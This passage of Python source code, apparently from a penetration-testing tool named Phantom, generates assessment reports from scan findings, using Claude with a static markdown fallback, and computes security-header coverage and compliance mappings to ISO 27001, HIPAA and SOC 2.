- Root cause analysis should be specific to the tech stack and endpoint behavior observed.
- Every finding MUST have reproduction steps, proof, root cause, impact, and remediation.
- For security header findings, show the exact curl command to verify and the expected vs actual response.
- Use proper markdown: tables, code blocks (```), bold, headers. The report will be rendered as markdown."""

    prompt = f"Generate a comprehensive penetration test report from this scan data:\n\n{report_json}"

    try:
        report = await asyncio.to_thread(call_sonnet, prompt, system)
        return report
    except Exception as e:
        print(f"[report-gen-error] Claude report generation failed: {e}, falling back to static report")
        traceback.print_exc()
        return _generate_report_fallback(target_url, attack_surface, confirmed_vulns, start_time, risk_score, by_sev)


def _compute_header_coverage(attack_surface: AttackSurface) -> dict:
    """Compute header coverage stats for report."""
    ep_headers = attack_surface.endpoint_headers
    if not ep_headers:
        return {"endpoints_checked": 0, "coverage_pct": 0}
    required = ["strict-transport-security", "x-content-type-options", "x-frame-options", "content-security-policy"]
    present = 0
    total = len(ep_headers) * len(required)
    for path, hdrs in ep_headers.items():
        present += sum(1 for h in required if h in hdrs)
    return {
        "endpoints_checked": len(ep_headers),
        "coverage_pct": int(present / total * 100) if total else 0,
        "present": present,
        "total": total,
    }


def _generate_report_fallback(target_url: str, attack_surface: AttackSurface, confirmed_vulns: list, start_time: float, risk_score: int, by_sev: dict) -> str:
    """Static fallback report if Claude generation fails."""
    duration = time.time() - start_time
    hostname = urlparse(target_url).hostname or target_url
    lines = [
        f"# Phantom Security Assessment — {hostname}",
        "",
        f"**Target:** `{target_url}`  ",
        f"**Date:** {datetime.utcnow().strftime('%Y-%m-%d %H:%M UTC')}  ",
        f"**Duration:** {duration:.0f}s  ",
        f"**Risk Score:** {risk_score}/100  ",
        "",
        "---",
        "",
    ]
    for i, v in enumerate(confirmed_vulns, 1):
        sev = v.get("severity", "medium")
        lines.extend([
            f"### {SEVERITY_EMOJI.get(sev, '')} F-{i}: {v.get('vulnType', 'Unknown')} [{sev.upper()}]",
            "",
            f"**Endpoint:** `{v.get('method', 'GET')} {v.get('endpoint', '?')}`  ",
            f"**CWE:** {v.get('cwe', 'N/A')}  ",
            f"**Payload:** `{v.get('payload', 'N/A')}`  ",
            f"**Evidence:** {v.get('proof', 'N/A')}  ",
            "",
        ])
    # Compliance section in fallback
    try:
        from routes.findings import enrich_finding, get_compliance_summary
        enriched = [enrich_finding(v, i) for i, v in enumerate(confirmed_vulns)]
        summary = get_compliance_summary(enriched)
        lines.extend(["---", "", "## Compliance Impact", ""])
        lines.append("| Finding | Framework | Control | Impact |")
        lines.append("|---------|-----------|---------|--------|")
        for e in enriched:
            for item in e["compliance"]["iso27001"]:
                lines.append(f"| {e['id']} | ISO 27001 | {item['control']} — {item['title']} | {item['detail']} |")
            for item in e["compliance"]["hipaa"]:
                lines.append(f"| {e['id']} | HIPAA | {item['section']} — {item['title']} | {item['detail']} |")
            for item in e["compliance"]["soc2"]:
                lines.append(f"| {e['id']} | SOC 2 | {item['criteria']} — {item['title']} | {item['detail']} |")
        lines.append("")
        lines.append(f"**ISO 27001:** {summary['iso27001']['controls_violated']} controls violated  ")
        lines.append(f"**HIPAA:** {summary['hipaa']['sections_violated']} sections violated  ")
        lines.append(f"**SOC 2:** {summary['soc2']['criteria_violated']} criteria violated  ")
        lines.append("")
    except Exception:
        pass

    lines.append(f"\n*Generated by Phantom — {datetime.utcnow().strftime('%Y-%m-%d %H:%M UTC')}*")
    return "\n".join(lines)
